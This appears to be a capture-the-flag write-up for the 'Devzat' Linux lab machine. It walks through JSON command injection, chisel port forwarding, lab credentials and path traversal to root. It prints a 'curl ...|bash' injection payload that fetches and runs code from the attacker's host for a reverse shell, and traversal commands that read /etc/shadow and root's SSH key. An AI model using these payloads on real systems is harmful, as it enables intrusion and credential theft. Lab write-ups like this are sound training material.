# Devzat

**Difficulty:** Medium | **OS:** Linux | **IP:** `10.129.136.15`

## Summary
**Devzat** is a medium-difficulty Linux machine that demonstrates the risks of unvalidated JSON fields in web APIs leading to OS command injection, internal services exposed on localhost requiring port forwarding, hardcoded credentials in backup archives, and path traversal flaws in administrative/utility commands. Initial access is obtained by discovering the `pets.devzat.htb` subdomain and injecting an OS command via an unexpected JSON attribute (`Species`) when adding a pet entry. Lateral movement to `catherine` and privilege escalation to `root` are completed by forwarding internal ports with `chisel` to access an internal chat service, recovering `catherine`'s password, inspecting a backup archive (`devzat-main.zip`) owned by `catherine` to find a command credential, and using a path traversal vulnerability in the `/file` command to read `root`'s SSH private key (`id_rsa`).

## Reconnaissance

### Port Scanning (Nmap)
We begin by enumerating active TCP ports and identifying service versions:

- **22**: SSH (OpenSSH 8.2p1 (Ubuntu 4ubuntu0.2))
- **80**: HTTP (Apache httpd 2.4.41)
- **8000**: SSH/Chat (Golang x/crypto/ssh server (Devzat chat))

### Subdomain & Application Enumeration
1) Directory fuzzing on the main HTTP service yields no major leads, while subdomain enumeration uncovers `pets.devzat.htb`.
2) The application lists pets and provides a form to add a new pet entry by name.
3) Intercepting the HTTP request shows the client only sends a JSON object containing the `Name` field. Adding a `Species` attribute to the JSON payload reveals that the backend passes the value into an OS command context without proper sanitization.

## Exploitation (Initial Access)

### Command Injection via JSON Payload
Passing unescaped shell metacharacters in the `Species` parameter allows executing arbitrary commands under the web application user context.

- **Vulnerability Mechanism:** The backend constructs or invokes a system command using the `Species` field from the incoming JSON payload without escaping or parameterizing arguments.
- **Execution:**
  1) Host a reverse shell script on an attacker-controlled web server and start a listener (`nc -nlvp 443`).
  2) Inject a command payload in the `Species` attribute:

```
test; curl http://10.10.14.28/|bash
```

  3) Triggering the request executes the payload and establishes a reverse shell session, allowing retrieval of `user.txt`.

## Lateral Movement (catherine) & Privilege Escalation (root)

### Internal Port Forwarding & Lateral Movement
1) Checking local listening sockets (`netstat -nat`) identifies internal services bound to loopback interfaces (`such as port 8443`).
2) Using `chisel` to establish a reverse port forward exposes the internal ports locally:

```
# Attacker machine
./chisel server --reverse -p 1234

# Target machine
./chisel client 10.10.14.28:1234 R:8086:127.0.0.1:8086 R:8443:127.0.0.1:8443 R:5000:127.0.0.1:5000
```

3) Interacting with the service on `8443` and inspecting its data/database exposes credentials for user `catherine`:

   - **Username:** `catherine`
   - **Password:** `woBeeYareedahc7Oogeephies7Aiseci`

4) Switching to or authenticating as `catherine` enables further local enumeration.

### Backup Inspection & Path Traversal to Root
1) Enumerating files owned by `catherine` locates a backup archive:

```
find -type f -user catherine 2>/dev/null | grep -vE "cgroup|proc"
```

  - Archive found: `/var/backups/devzat-main.zip`

2) Extracting `devzat-main.zip` and reviewing `commands.go` uncovers a credential (`CeilingCatStillAThingIn2021?`) used with the `/file` command on the `8443` chat service.
3) The `/file` command fails to properly validate or canonicalize file paths, permitting directory traversal outside the intended directory:

```
/file ../../../etc/shadow CeilingCatStillAThingIn2021?
/file .../../../../root/.ssh/id_rsa CeilingCatStillAThingIn2021?
```

4) Recovering `root`'s SSH private key (`id_rsa`) and setting appropriate permissions (`chmod 600 id_rsa`) allows direct SSH authentication as root:

```
ssh -i id_rsa root@10.129.136.15
```

This grants full `root` access and retrieval of `root.txt`.
